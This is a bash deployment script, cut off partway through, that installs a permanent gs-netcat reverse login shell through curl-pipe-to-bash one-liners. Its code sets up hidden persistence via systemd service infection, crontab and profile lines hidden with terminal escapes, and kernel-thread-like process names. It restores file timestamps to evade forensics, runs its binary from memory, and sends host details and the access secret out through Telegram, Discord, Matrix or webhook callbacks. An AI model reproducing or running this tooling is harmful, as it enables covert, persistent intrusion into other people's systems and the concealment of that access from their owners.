#! /usr/bin/env bash

# Install and start a permanent gs-netcat reverse login shell
#
# See https://www.gsocket.io/deploy/ for examples.
#
# This script is typically invoked like this as root or non-root user:
#   $ bash -c "$(curl -fsSL https://gsocket.io/y)"
#   $ bash -c "$(curl -fsSL https://github.com/hackerschoice/binary/raw/refs/heads/main/gsocket/y)"
#
# Connect
#   $ S=MySecret bash -c "$(curl -fsSL https://gsocket.io/y)"
# Pre-set a secret:
#   $ X=MySecret bash -c "$(curl -fsSL https://gsocket.io/y)"
# Uninstall
#   $ GS_UNDO=1 bash -c" $(curl -fsSL https://gsocket.io/y)"
#
# Other variables:
# GS_DEBUG=1
#		- Verbose output
#		- Shorter timeout to restart crontab etc
#       - Often used like this:
#         GS_HOST=127.0.0.1 GS_PORT=4443 GS_DEBUG=1 GS_USELOCAL=1 GS_NOSTART=1 GS_NOINST=1 ./deploy.sh
#         GS_HOST=127.0.0.1 GS_PORT=4443 GS_DEBUG=1 GS_USELOCAL=1 GS_USELOCAL_GSNC=../tools/gs-netcat GS_NOSTART=1 GS_NOINST=1 ./deploy.sh
# GS_USELOCAL=1
#       - Use local binaries (do not download)
# GS_USELOCAL_GSNC=<path to gs-netcat binary>
#       - Use local gs-netcat from source tree
# GS_NOSTART=1
#       - Do not start gs-netcat (for testing purpose only)
# GS_NOINST=1
#		- Do not install gsocket
# GS_NOTEST=1
#       - Do not test Global Socket Relay Network
# GS_OSARCH=x86_64-linux or mipsel32-linux etc
#       - Force architecture to a specific package (for testing purpose only)
# GS_PREFIX=
#		- Use 'path' instead of '/' (needed for packaging/testing)
# GS_URL_BASE=https://gsocket.io
#		- Specify URL of static binaries
# GS_URL_BIN=
#		- Specify URL of static binaries, defaults to https://${GS_URL_BASE}/bin
# GS_DSTDIR="/tmp/foobar/blah"
#		- Specify custom installation directory
# GS_BEACON=30
#       - Only connect back every 30 minutes and check for a client.
# GS_NOINFECT=1
#       - Try NO to infect a systemd service before any other persistency
# GS_NOFFPID=1
#       - Do not fast forward to a small pid.
# GS_BC=1
#       - Encrypt binary with bincrypter
# GS_NOREEXEC=1
#       - Do not re-exec or change argv0.
# GS_NOCCG=1
#       - Do not change cgroup (for systemd)
# GS_NOSYSTEMD=1
#       - Do not install systemd service
# GS_NOCRONTAB=1
#       - Disable crontab persistency (do not install in crontab).
# GS_NOLINEHIDING=1
#       - Do not try to hide the crontab/profile lines with terminal escapes.
# GS_NONOTE=1
#       - Do not include "Dont remove this line" warning in crontab/profile [default=1].
# GS_NOENC=1
#       - Do not base64/xxd encode profile/crontab strings.
# GS_NOMEMEXEC=1
#       - When S= is used, do not use memexec but download to file system instead.
# GS_NAME="[kcached]"
#       - Specify custom hidden name file & process. Default is picked at random.
# GS_BIN="fg"
#       - Specify custom name for binary on filesystem
# GS_SERVICE="supervise"
#       - Name for systemd's supervise.service
#       - Set to GS_BIN by default
# GS_DL=wget
#       - Command to use for download. =wget or =curl.
# GS_TG_TOKEN=
#       - Telegram Bot ID, =5794110125:AAFDNb...
# GS_TG_CHATID=
#       - Telegram Chat ID, =-8834838...
# GS_DISCORD_KEY=
#       - Discord API key, ="1106565073956253736/mEDRS5iY0S4sgUnRh8Q5pC4S54zYwczZhGOwXvR3vKr7YQmA0Ej1-Ig60Rh4P_TGFq-m"
# GS_WEBHOOK_KEY=
#       - https://webhook.site key, ="dc3c1af9-ea3d-4401-9158-eb6dda735276"
# GS_WEBHOOK=
#       - Generic webhook, ="https://foo.blah/log.php?s=\${GS_SECRET}"
# GS_DNSHOOK=<domain name>
#       - Request <SECRET>.<domain-name>. See https://app.interactsh.com
# GS_MTX_TOKEN=
#       - Matrix Token, ="mat_..."
# GS_MTX_ROOMID=
#       - Matrix Room ID, ='!qr...' or ='!rq...s:matrix.org'
# GS_MTX_HOME=
#       - Matrix home server, ="matrix.org"
# GS_HOST=
#       - IP or HOSTNAME of the GSRN-Server. Default is to use THC's infrastructure.
#       - See https://github.com/hackerschoice/gsocket-relay
# GS_PORT=
#       - Port for the GSRN-Server. Default is 443.
# GS_DOMAIN=
#       - use [a-z].gs.<GS_DOMAIN> to resolve relay addresses.
# GS_WORKDIR=
#       - Set the HOME directory (e.g. try GS_WORKDIR=/dev/shm).

# If called like: 'bash -c "$(curl -fsSL https://.../deploy.sh)"' then
# the ps-output will show the entire script as command line. To "kill" the command
# line we re-exec and call eval on the string.
[ -z "$GS_NOEVAL" ] && [ "${#BASH_EXECUTION_STRING}" -gt 128 ] && GS_NOEVAL="$BASH_EXECUTION_STRING" IFS="" exec bash -c 'eval "$GS_NOEVAL"'
unset GS_NOEVAL

# Global Defines
###----BEGIN changed by CICD script-----
CICD_GS_BRANCH=
GS_HOST_MASTER_IP=212.132.106.24
###-----END-----
[[ $CICD_GS_BRANCH == "master" ]] && unset CICD_GS_BRANCH
[[ -z $GS_BRANCH ]] && GS_BRANCH="${CICD_GS_BRANCH}"
unset CICD_GS_BRANCH
SCRIPT_DEPLOY_NAME="y"

# URL_BASE_CDN="https://cdn.gsocket.io"
# URL_BASE_X="https://gsocket.io"

# DEFAULT: Pure GitHub in case user uses the deploy.sh from GitHub repo.
# GitHub Actions change the URL_BASE_* to gsocket.io when _this_ script is uploaded to gsocket.io.
URL_BASE_CDN="https://github.com/hackerschoice/gsocket.io/raw/refs/heads/gh-pages"
URL_BASE_X="https://github.com/hackerschoice/binary/raw/refs/heads/main/gsocket"

# -----BEGIN deploy_server.sh HOOK-----
# These stubs are filled out by deploy_server.sh:
IS_DEPLOY_SERVER=
URL_BASE=
DS_GS_HOST=
DS_GS_PORT=
DS_GS_BEACON=
DS_GS_NAME=
DS_GS_BIN=
gs_deploy_webhook=
GS_WEBHOOK_404_OK=
# -----END deploy_server.sh HOOK-----
[[ -n $URL_BASE ]] && [[ -z $GS_URL_BASE ]] && GS_URL_BASE="$URL_BASE"
[[ -n $IS_DEPLOY_SERVER ]] && unset GS_BRANCH
[ -z "$GS_HOST" ] && GS_HOST="$DS_GS_HOST"
[ -z "$GS_PORT" ] && GS_PORT="$DS_GS_PORT"
[ -z "$GS_BEACON" ] && GS_BEACON="$DS_GS_BEACON"
[ -z "$GS_NAME" ] && GS_NAME="$DS_GS_NAME"
[ -z "$GS_BIN" ] && GS_BIN="$DS_GS_BIN"
[ -n "$gs_deploy_webhook" ] && GS_WEBHOOK="$gs_deploy_webhook"
unset gs_deploy_webhook DS_GS_HOST DS_GS_PORT DS_GS_BEACON DS_GS_NAME DS_GS_BIN

[ -z "$GS_NOLINEHIDING" ] && _ESC_CLEARLN=$'\e'"[2K"$'\e'"[1A"

ORIG_ARGS=("$@")
[[ -n $GS_URL_BASE ]] && {
	URL_BASE_CDN="${GS_URL_BASE}"
	URL_BASE_X="${GS_URL_BASE}"
}
[[ -n $GS_BRANCH ]] && {
	URL_BASE_CDN+="/${GS_BRANCH}"
	URL_BASE_X+="/${GS_BRANCH}"
}
URL_BIN="${URL_BASE_CDN}/bin"       # mini & stripped version
[ -n "$GS_URL_BIN" ] && URL_BIN="${GS_URL_BIN}"
[ -z "$GS_URL_DEPLOY" ] && GS_URL_DEPLOY="${URL_BASE_X}/${SCRIPT_DEPLOY_NAME}"
unset URL_BASE_CDN URL_BASE_X

# WEBHOOKS are executed after a successful install
# shellcheck disable=SC2016 #Expressions don't expand in single quotes, use double quotes for that.
msg='$(hostname) --- $(uname -rom) --- ${GS_HOST:+GS_HOST=${GS_HOST} }gs-netcat -i -s ${GS_SECRET}${GS_BEACON:+ -w}'
### Telegram
# GS_TG_TOKEN="5794110125:AAFDNb..."
# GS_TG_CHATID="-8834838..."
[[ -n $GS_TG_TOKEN ]] && [[ -n $GS_TG_CHATID ]] && {
	GS_WEBHOOK_CURL=("--data-urlencode" "text=${msg}" "https://api.telegram.org/bot${GS_TG_TOKEN}/sendMessage?chat_id=${GS_TG_CHATID}&parse_mode=html")
	GS_WEBHOOK_WGET=("https://api.telegram.org/bot${GS_TG_TOKEN}/sendMessage?chat_id=${GS_TG_CHATID}&parse_mode=html&text=${msg}")
}
### Generic URL as webhook (any URL)
[[ -n $GS_WEBHOOK ]] && {
	GS_WEBHOOK_CURL=("$GS_WEBHOOK")
	GS_WEBHOOK_WGET=("$GS_WEBHOOK")
}
### webhook.site
# GS_WEBHOOK_KEY="dc3c1af9-ea3d-4401-9158-eb6dda735276"
[[ -n $GS_WEBHOOK_KEY ]] && {
	# shellcheck disable=SC2016 #Expressions don't expand in single quotes, use double quotes for that.
	data='{"hostname": "$(hostname)", "system": "$(uname -rom)", "access": "${GS_HOST:+GS_HOST=${GS_HOST} }gs-netcat -i -s ${GS_SECRET}${GS_BEACON:+ -w}'
	GS_WEBHOOK_CURL=('-H' 'Content-type: application/json' '-d' "${data}" "https://webhook.site/${GS_WEBHOOK_KEY}")
	GS_WEBHOOK_WGET=('--header=Content-Type: application/json' "--post-data=${data}" "https://webhook.site/${GS_WEBHOOK_KEY}")
}
### discord webhook
# GS_DISCORD_KEY="1106565073956253736/mEDRS5iY0S4sgUnRh8Q5pC4S54zYwczZhGOwXvR3vKr7YQmA0Ej1-Ig60Rh4P_TGFq-m"
[[ -n $GS_DISCORD_KEY ]] && {
	data='{"username": "gsocket", "content": "'"${msg}"'"}'
	GS_WEBHOOK_CURL=('-H' 'Content-Type: application/json' '-d' "${data}" "https://discord.com/api/webhooks/${GS_DISCORD_KEY}")
	GS_WEBHOOK_WGET=('--header=Content-Type: application/json' "--post-data=${data}" "https://discord.com/api/webhooks/${GS_DISCORD_KEY}")
}
### Matrix
# GS_MTX_TOKEN="mat_8KI...."
# GS_MTX_ROOMID="!Ekq...JiQs:matrix.org"
[[ -n $GS_MTX_TOKEN ]] && [[ -n $GS_MTX_ROOMID ]] && {
    # GS_MTX_HOME could be specified through GS_MTX_ROOMID (e.g., !Ekq...JiQs:matrix.org)
    # May fail if user use custom homeserver without specifying GS_MTX_HOME
    [[ -z $GS_MTX_HOME ]] && GS_MTX_HOME="${GS_MTX_ROOMID#*:}"
	[ -n "$GS_MTX_HOME" ] && {
		GS_MTX_ROOMID="${GS_MTX_ROOMID//\!/%21}"
		data='{"msgtype": "m.text", "body": "'"${msg}"'"}'
		GS_WEBHOOK_CURL=('-H' 'Content-Type: application/json' '-H' 'Authorization: Bearer ${GS_MTX_TOKEN}' '-d' "${data}" "https://${GS_MTX_HOME}/_matrix/client/r0/rooms/${GS_MTX_ROOMID}/send/m.room.message")
		GS_WEBHOOK_WGET=('--header=Content-Type: application/json' '--header=Authorization: Bearer ${GS_MTX_TOKEN}' "--post-data=${data}" "https://${GS_MTX_HOME}/_matrix/client/r0/rooms/${GS_MTX_ROOMID}/send/m.room.message")
	}
}
unset data msg

DL_CRL="bash -c \"\$(curl -fsSL $GS_URL_DEPLOY)\""
DL_WGT="bash -c \"\$(wget -qO-  $GS_URL_DEPLOY)\""

bin_hidden_name_arr=("supervise" "restart" "usbmon" "fg" "bg")
BIN_HIDDEN_NAME_DEFAULT="${bin_hidden_name_arr[$((RANDOM % ${#bin_hidden_name_arr[@]}))]}"

service_hidden_name_arr=("supervise" "init" "restart" "monitor" "update")
SERVICE_HIDDEN_NAME_DEFAULT="${service_hidden_name_arr[$((RANDOM % ${#service_hidden_name_arr[@]}))]}"

# Can not use '[kcached/0]'. Bash without bashrc shows "/0] $" as prompt. 
proc_name_arr=("sshd:" "[kthreadd]" "[kstrp]" "[watchdogd]" "[ksmd]" "[kswapd0]" "[card0-crtc8]" "[mm_percpu_wq]" "[rcu_preempt]" "[kworker]" "[raid5wq]" "[slub_flushwq]" "[netns]" "[kaluad]")
PROC_HIDDEN_NAME_DEFAULT="${proc_name_arr[$((RANDOM % ${#proc_name_arr[@]}))]}"
# for str in "${proc_name_arr[@]}"; do
# 	PROC_HIDDEN_NAME_RX+="|$(echo "$str" | sed 's/[^a-zA-Z0-9_-]/\\&/g')"
# done
# PROC_HIDDEN_NAME_RX="${PROC_HIDDEN_NAME_RX:1}"

# ~/.config/<NAME>
config_dir_name_arr=("mc" "procps" "pulse" "Thunar" "powershell" "dconf")
CONFIG_DIR_NAME_DEFAULT="${config_dir_name_arr[$((RANDOM % ${#config_dir_name_arr[@]}))]}"

### DEFAULTS:
# GS_INFECT=1
# GS_NOTE=1
GS_FFPID=1
GS_REEXEC=1
[ -z "$GS_SYSTEMD_PERSIST" ] && GS_SYSTEMD_PERSIST="oneshot"
GS_MEMEXEC=1
#GS_SYSTEMD_PERSIST="default"

[ -n "$GS_NOINFECT" ] && unset GS_INFECT
[ -n "$GS_NONOTE" ] && unset GS_NOTE
[ -n "$GS_NOFFPID" ] && { unset GS_FFPID GS_NOFFPID; }
[ -n "$GS_NOREEXEC" ] && unset GS_REEXEC
[ -n "$GS_NOMEMEXEC" ] && unset GS_MEMEXEC
# If no MEMEXEC then also disable BC (which depends on MEMEXEC)
[ -z "$GS_MEMEXEC" ] && unset GS_BC # implied
unset SYSTEMD_INSTALL_CHECK_IS_ACTIVE

# systemd candidates for binary infection
# res=$(command -v dbus-daemon) && {
# 	INFECT_BIN_NAME_ARR+=("${res:?}")
# 	INFECT_SYSCTL_NAME_ARR+=("dbus")
# }
# res=$(command -v /lib/systemd/systemd-journald) && {
# 	INFECT_BIN_NAME_ARR+=("${res:?}")
# 	INFECT_SYSCTL_NAME_ARR+=("systemd-journald")
# }
# res=$(command -v /lib/systemd/systemd-udevd) && {
# 	INFECT_BIN_NAME_ARR+=("${res:?}")
# 	INFECT_SYSCTL_NAME_ARR+=("systemd-udevd")
# }
# res=$(command -v rsyslogd) && {
# 	INFECT_BIN_NAME_ARR+=("${res:?}")
# 	INFECT_SYSCTL_NAME_ARR+=("rsyslog")
# }
# => Got notification message from PID 52031, but reception only permitted for main PID 52029
res=$(command -v agetty) && {
	INFECT_BIN_NAME_ARR+=("${res:?}")
	if systemctl is-active --quiet 'getty@tty1' &>/dev/null; then
		INFECT_SYSCTL_NAME_ARR+=("getty@tty1")
		systemctl show 'getty@tty1' --property=ExecStart | grep -qm1 -F "noclear" && INFECT_SYSTEMD_ARGV_MATCH="noclear"
	elif systemctl is-active --quiet 'serial-getty@ttyS0' &>/dev/null; then
		INFECT_SYSCTL_NAME_ARR+=("serial-getty@ttyS0")
		INFECT_SYSTEMD_ARGV_MATCH="ttyS0"
	fi
}
res=$(command -v cron) && {
	INFECT_BIN_NAME_ARR+=("${res:?}")
	INFECT_SYSCTL_NAME_ARR+=("cron")
}

# Names for 'uninstall' (including names from previous versions)
BIN_HIDDEN_NAME_RM=("${bin_hidden_name_arr[@]}" "core" "defunct" "gs-dbus" "gs-db")
CONFIG_DIR_NAME_RM=("${config_dir_name_arr[@]}" "htop" "dbus")
service_hidden_name_arr_rm=("${service_hidden_name_arr[@]}" "defunct" "gs-dbus" "gs-db")

[[ -t 1 ]] && {
	CY="\033[1;33m" # yellow
	CG="\033[1;32m" # green
	CR="\033[1;31m" # red
	CB="\033[1;34m" # blue
	CM="\033[1;35m" # magenta
	CC="\033[1;36m" # cyan
	CDR="\033[0;31m" # red
	CDB="\033[0;34m" # blue
	CDG="\033[0;32m" # green
	CDY="\033[0;33m" # yellow
	CDC="\033[0;36m" # cyan
	CF="\033[2m"    # faint
	CN="\033[0m"    # none
	CW="\033[1;37m"
	CUL="\e[4m"	 # underline
	CRY="\e[0;33;41m"  # YELLOW on RED (warning)
}

if [[ -z "$GS_DEBUG" ]]; then
	DEBUGF(){ :;}
else
	DEBUGF(){ echo -e "${CY}DEBUG:${CN} $*";}
fi

# Replaced during release-build with _bincrypter() from https://github.com/hackerschoice/bincrypter:
# cat bincrypter.sh | sed -n '/%%BEGIN_BC_FUNC%%/,/%%END_BC_FUNC%%/p' | grep -vE '(^\s*$|^\s*\#)' >/tmp/bc_stub
# perl -ne 'print; if (/^# %%BINCRYPTER_HOOK%%/) { open($i,"<","/tmp/bc_stub"); print(<$i>); }; ' <deploy/deploy.sh >/tmp/y
# %%BINCRYPTER_HOOK%%
declare -F _bincrypter >/dev/null || {
	# Fallback to bincrypter binary (if installed; mostly for development)
	command -v bincrypter >/dev/null && {
		DEBUGF "Using systemwide bincrypter"
		_bincrypter() { bincrypter "$@"; }
	}
}

_ts_fix()
{
	local fn
	local ts
	local args
	local ax
	fn="$1"
	ts="$2"

	args=() #OSX, must init or " " in touch " " -r 

	[[ ! -e "$1" ]] && return
	[[ -z $ts ]] && return

	# Change the symlink for ts_systemd_fn items
	[[ -n "$3" ]] && args=("-h")

	# Either reference by Timestamp or File
	[[ "${ts:0:1}" = '/' ]] && {
		[[ ! -e "${ts}" ]] && ts="/etc/ld.so.conf"
		ax=("${args[@]}" "-r" "$ts" "$fn")
		touch "${ax[@]}" 2>/dev/null
		return
	}
	ax=("${args[@]}" "-t" "$ts" "$fn")
	touch "${ax[@]}" 2>/dev/null && return
	# If 'date -r' or 'touch -t' failed:
	ax=("${args[@]}" "-r" "/etc/ld.so.conf" "$fn")
	touch "${ax[@]}" 2>/dev/null
}

# Restore timestamp of files
ts_restore()
{
	local fn
	local n
	local ts

	[[ ${#_ts_fn_a[@]} -ne ${#_ts_ts_a[@]} ]] && { echo >&2 "Ooops"; return; }

	n=0
	while :; do
		[[ $n -eq "${#_ts_fn_a[@]}" ]] && break
		ts="${_ts_ts_a[$n]}"
		fn="${_ts_fn_a[$n]}"
		# DEBUGF "RESTORE-TS ${fn} ${ts}"
		((n++))

		_ts_fix "$fn" "$ts"
	done
	unset _ts_fn_a
	unset _ts_ts_a

	n=0
	while :; do
		[[ $n -eq "${#_ts_systemd_ts_a[@]}" ]] && break
		ts="${_ts_systemd_ts_a[$n]}"
		fn="${_ts_systemd_fn_a[$n]}"
		# DEBUGF "RESTORE-LAST-TS ${fn} ${ts}"
		((n++))

		_ts_fix "$fn" "$ts" "symlink"
	done
	unset _ts_systemd_fn_a
	unset _ts_systemd_ts_a
}

ts_is_marked()
{
	local fn
	local a
	fn="$1"

	for a in "${_ts_fn_a[@]}"; do
		[[ "$a" = "$fn" ]] && return 0 # True
	done

	return 1 # False
}

# There are some files which need TimeStamp update after all other TimeStamps
# have been fixed. Notable /etc/systemd/system/multi-user.target.wants
# ts_add_last [file] <reference file>
ts_add_systemd()
{
	local fn
	local ts
	local ref
	fn="$1"
	ref="$2"

	ts="$ref"
	[[ -z $ref ]] && {
		ts="$(date -r "$fn" +%Y%m%d%H%M.%S 2>/dev/null)" || return
	}

	# Note: _ts_systemd_ts_a may store a number or a directory (start with '/')
	_ts_systemd_ts_a+=("$ts")
	_ts_systemd_fn_a+=("$fn")
}

# Determine the Timestamp of the file $fn that is about to be
# created (or already exists).
# Sets $_ts_ts to Timestamp.
# Usage: _ts_get_ts [$fn]
_ts_get_ts()
{
	local fn
	local n
	local pdir
	local oldest
	fn="$1"
	pdir="$(dirname "$1")"

	unset _ts_ts
	unset _ts_pdir_by_us
	# Inherit Timestamp if parent directory was created
	# by us.
	n=0
	while :; do
		[[ $n -eq "${#_ts_fn_a[@]}" ]] && break
		[[ "$pdir" = "${_ts_mkdir_fn_a[$n]}" ]] && {
			_ts_ts="${_ts_ts_a[$n]}"
			_ts_pdir_by_us=1
			# DEBUGF "Parent ${pdir} created by us."
			return
		}
		((n++))
	done

	# Check if file exists.
	[[ -e "$fn" ]] && _ts_ts="$(date -r "$fn" +%Y%m%d%H%M.%S 2>/dev/null)" && return

	# Take ts from oldest file in directory
	# shellcheck disable=SC2012 #Use find instead of ls => not portable
	oldest="${pdir}/$(ls -atr "${pdir}" 2>/dev/null | head -n1)"
	_ts_ts="$(date -r "$oldest" +%Y%m%d%H%M.%S 2>/dev/null)"
}


_ts_add()
{
	# Retrieve TimeStamp for $1
	_ts_get_ts "$1"
	# Add TimeStamp
	_ts_ts_a+=("$_ts_ts")
	_ts_fn_a+=("$1");
	_ts_mkdir_fn_a+=("$2")
}

# Return 0 if not yet marked. Error if already marked.
_ts_add_pdir() {
	local pdir

	pdir="$(dirname "${1:?}")"
	ts_is_marked "$pdir" && return 200

	_ts_add "$pdir" "<NOT BY ADD_PDIR>"
}

# Note: Do not use global _ts variables except _ts_ts
# Usage: mk_file [filename]
mk_file()
{
	local fn
	local pdir_added
	fn="$1"
	local exists

	[ -d "$fn" ] && { ERR_LOG="File '$fn' already exists and is a directory."; return 254; }

	# DEBUGF "${CC}MK_FILE($fn)${CN}"
	_ts_add_pdir "$fn" && pdir_added=1
	[ -e "$fn" ] && exists=1
	ts_is_marked "$fn" || {
		# HERE: Not yet tracked
		_ts_get_ts "$fn"
		# Do not add if creation fails.
		touch "$fn" 2>/dev/null || {
			# HERE: Permission denied
			[[ -n "$pdir_added" ]] && {
				# Remove pdir if it was added above
				# Bash <5.0 does not support arr[-1]
				# Quote (") to silence shellcheck
				unset "_ts_ts_a[${#_ts_ts_a[@]}-1]"
				unset "_ts_fn_a[${#_ts_fn_a[@]}-1]"
				unset "_ts_mkdir_fn_a[${#_ts_mkdir_fn_a[@]}-1]"
			}
			ERR_LOG="Permission denied: '$fn'"
			return 69 # False
		}
		[[ -z $exists ]] && chmod 600 "$fn"
		_ts_ts_a+=("$_ts_ts")
		_ts_fn_a+=("$fn");
		_ts_mkdir_fn_a+=("<NOT BY XMKDIR>")
		return
	}

	touch "$fn" 2>/dev/null || return
	[[ -z $exists ]] && chmod 600 "$fn"
	true
}

xrmdir()
{
	local fn
	local pdir
	fn="$1"

	[[ ! -d "$fn" ]] && return
	_ts_add_pdir "$fn"

	rmdir "${fn:?}" 2>/dev/null
}

xrm() {
	local pdir
	local fn
	fn="$1"

	[[ ! -f "$fn" ]] && return
	_ts_add_pdir "$fn"

	rm -f "${fn:?}" 2>/dev/null
}

# Create a directory if it does not exist and fix timestamp
# xmkdir [directory] <ts reference file>
xmkdir() {
	local fn
	local pdir
	fn="$1"

	DEBUGF "${CG}XMKDIR($fn)${CN}"
	pdir="$(dirname "$fn")"
	true # reset $?
	[[ -d "$fn" ]] && return     # Directory already exists
	[[ ! -d "$pdir" ]] && return # Parent dir does not exists (Huh?)

	# Check if parent is being tracked
	ts_is_marked "$pdir" || {
		# HERE: Parent not tracked
		# We did not create the parent or we would be tracking it.
		_ts_add "$pdir" "<NOT BY XMKDIR>"
	}

	# Check if new directory is already tracked
	ts_is_marked "$fn" || {
		# HERE: Not yet tracked (normal case)
		_ts_add "$fn" "$fn" # We create the directory (below)
	}

	mkdir "$fn" 2>/dev/null || return
	chmod 700 "$fn"
	true
}

xcp() {
	local src="$1"
	local dst="$2"

	{ [ -z "$2" ] || [ "$2" == "-" ]; } && { cat "$src"; return; }
	# DEBUGF "${CG}XCP($src, $dst)${CN}"
	# Must create file first so that SELinux does not inherit the user_tmp_t flag
	mk_file "$dst" || return
	cp "$src" "$dst" || return
	return 0
}

xmv() {
	local src="$1"
	local dst="$2"

	_ts_add_pdir "$dst"
	_ts_add_pdir "$src"
	[[ -e "$dst" ]] && rm -f "$dst"

	mv "$src" "$dst"
	return 0
}


exit_code() {
	ts_restore

	exit "$1"
}

errexit() {
	[[ -z "$1" ]] || echo -e >&2 "${CR}$*${CN}"

	exit_code 255
}

try_execbin() {
	local fn="${1:?}"
	local is_try_ldso="${2}"

	# ~/.config/* bins can be set as 600 permission and started with /lib/ld.so
	[[ -n "$is_try_ldso" ]] && [[ -n "$LDSO" ]] && {
		chmod 600 "$fn"
		"$LDSO" "${fn}" -g &>/dev/null && return 0
	}

	chmod 700 "$fn"
	# Between 28th April and end of May 2020 we accidentially
	# over wrote /bin/true with gs-bd binary. Thus we use -g
	# to make true, id and gs-bd return true (in case it's gs-bs).
	"${fn}" -g &>/dev/null || return 255
	# LDSO failed but normal execution worked. Discard LDSO method.
	unset LDSO

	return 0
}

# Test if directory can be used to store executeable
# try_dstdir "/tmp/.gs-foobar"
# Return 0 on success.
try_dstdir()
{
	local dstdir="${1:?}"
	local trybin
	local is_try_ldso="${2}"
	local is_need_rmdir

	# Create directory if it does not exists.
	[[ ! -d "${dstdir}" ]] && { xmkdir "${dstdir}" || return 101; _IS_DSTDIR_CREATED=1; is_need_rmdir=1; }

	DSTBIN="${dstdir}/${BIN_HIDDEN_NAME}"
 
	mk_file "$DSTBIN" || { [ -n "$is_need_rmdir" ] && xrmdir "$dstdir"; return 102; }

	# Find an executeable and test if we can execute binaries from
	# destination directory (no noexec flag)
	# /bin/true might be a symlink to /usr/bin/true
	for ebin in "/bin/true" "/usr/bin/true" "$(command -v id)"; do
		[[ -z $ebin ]] && continue
		[[ -e "$ebin" ]] && break
	done
	[[ ! -e "$ebin" ]] && return 0 # True. Try our best

	# Must use same name on busybox-systems
	trybin="${dstdir}/$(basename "$ebin")"

	# /bin/true might be a symlink to /usr/bin/true
	[[ "$ebin" -ef "$trybin" ]] && return 0
	mk_file "$trybin" || { [ -n "$is_need_rmdir" ] && xrmdir "$dstdir"; return 103; }

	cp "$ebin" "$trybin" &>/dev/null && {
		try_execbin "${trybin:?}" "${is_try_ldso}" && {
			rm -f "${trybin:?}"
			return 0
		}
	}
	[ -n "$is_need_rmdir" ] && xrmdir "$dstdir"
	return 255
}

output_memexec() {
	[[ "$OSNAME" != "linux" ]] && return
	echo -e "Alternativly, cut & paste the following to deploy to memory:"
	[[ -z "$X" ]] && {
		echo -e "${CDC}X=${CDY}SecretChangeMe${CDR} ${CRY}# <--- CHANGE THIS!${CN}"
	}
	echo -e "${CM}${DL[*]} ${URL_BIN}/${SRC_PKG} | \\"
	echo "GS_ARGS=\"-ilD -s \${X:?}\" \\"
	echo -n 'perl '"'"'-efor(319,279){($f=syscall$_,$",1)>0&&last};open($o,">&=".$f);print$o(<STDIN>);exec{"/proc/$$/fd/$f"}X,@ARGV'"'"' --'
	echo -e "${CN}"
}

init_dstbin_exit() {
	echo -e >&2 "${CR}ERROR: Can not find writeable and executable directory.${CN}"
	WARN "Try setting GS_DSTDIR= to a writeable and executable directory."
	[ -z "$S" ] && output_memexec
	errexit
}

# Called _after_ init_vars() at the end of init_setup.
init_dstbin()
{
	if [[ -n "$GS_DSTDIR" ]]; then
		try_dstdir "${GS_DSTDIR}" "" && return
		errexit "FAILED: GS_DSTDIR=${GS_DSTDIR} is not writeable and executeable."
	fi

	[ -n "$S" ] && {
		try_dstdir "/dev/shm/.gsusr-${UID}" "1" && return
		try_dstdir "/var/tmp/.gsusr-${UID}" "1" && return
		try_dstdir "/tmp/.gsusr-${UID}" "1" && return
		try_dstdir "${PWD}" "1" && return

		init_dstbin_exit
	}
	# Try systemwide installation first. Do not use LDSO-method for installs to /usr/sbin
	try_dstdir "${GS_PREFIX}/usr/sbin" "" && return

	# Try user installation
	[[ ! -d "${GS_PREFIX}${HOME}/.config" ]] && xmkdir "${GS_PREFIX}${HOME}/.config"
	try_dstdir "${GS_PREFIX}${HOME}/.config/${CONFIG_DIR_NAME}" "1" && return

	# Try current working directory
	try_dstdir "${PWD}" "1" && { IS_DSTBIN_CWD=1; return; }

	# Try /var/tmp/.gsusr-*
	try_dstdir "/var/tmp/.gsusr-${UID}" "1" && { IS_DSTBIN_TMP=1; return; }

	# Try /tmp/.gsusr-*
	try_dstdir "/tmp/.gsusr-${UID}" "1" && { IS_DSTBIN_TMP=1; return; }

	# Try /dev/shm as last resort
	try_dstdir "/dev/shm" "1" && { IS_DSTBIN_TMP=1; return; }

	init_dstbin_exit
}

try_encode()
{
	local enc
	local dec
	local teststr
	prg="$1"
	enc="$2"
	dec="$3"

	teststr="blha|;id-u \'this is a long test of a very long string to test encodign decoding process # foobar"

	[[ -n $ENCODE_STR ]] && return

	command -v "$prg" >/dev/null && [[ "$(echo "$teststr" | $enc 2>/dev/null| $dec 2>/dev/null)" = "$teststr" ]] || return
	ENCODE_STR="$enc"
	DECODE_STR="$dec"
}


# Return TRUE if we are 100% sure it's little endian
# Only used for MIPS & ARM where it should default to BIG endian (unless we are 100% sure it's LE).
is_le()
{
	local str

	command -v od >/dev/null && command -v awk >/dev/null  && {
		str="$(echo -n I | od -o | awk 'FNR==1{ print substr($2,6,1)}')"
		[[ "$str" == "1" ]] && return 0
		[[ "$str" == "0" ]] && return 255
	}

	command -v python >/dev/null && {
		str="$(python -c 'import sys; print(sys.byteorder)')"
		[[ "$str" == "little" ]] && return 0
		[[ "$str" == "big" ]] && return 255
	}

	command -v perl >/dev/null && {
		str="$(perl -MConfig -e 'print "$Config{byteorder}\n";')"
		[[ "$str" == "1"* ]] && return 0
		[[ "$str" == "87654321" ]] && return 255
		[[ "$str" == "4321" ]] && return 255
	}

	command -v printf >/dev/null && command -v hexdump >/dev/null && {
		printf '\x01\x02' | hexdump -x | grep -q 0201 && return 0
		printf '\x01\x02' | hexdump -x | grep -q 0102 && return 255
	}

	# command -v lscpu >/dev/null && {
	# 	# lscpu LIES on qemu/s390x (should be BIG).
	# 	[[ $(lscpu) == *"Little Endian"* ]] && return 0
	# }

	return 255
}


# Return 0 (TRUE) if it is 64 bit arch. Default is FALSE (32bit)
is_64bit() {
	command -v getconf >/dev/null && [[ "$(getconf LONG_BIT)" == "64" ]] && return 0
	command -v lscpu >/dev/null && [[ "$(lscpu)" == *"64-bit"* ]] && return 0
	command -v uname >/dev/null && [[ "$(uname -m)" == *"64"* ]] && return 0
	return 255		
}

init_vars()
{
	local arch
	local osname
	local service
	local str
	arch=$(uname -m)
	local phome

	# set PWD if not set
	[[ -z "$PWD" ]] && PWD="$(pwd 2>/dev/null)"

	[[ "$GS_BEACON" -eq 0 ]] && unset GS_BEACON
	[[ "$GS_BEACON" -gt 0 ]] && [[ "$GS_BEACON" -lt 10 ]] && GS_BEACON=10
	[[ "$GS_DEBUG" -eq 0 ]] && unset GS_DEBUG

	local osname
	osname="$(uname -s)"
	OSNAME="linux" # DEFAULT
	if [[ "$osname" == *FreeBSD* ]]; then
		OSNAME="freebsd"
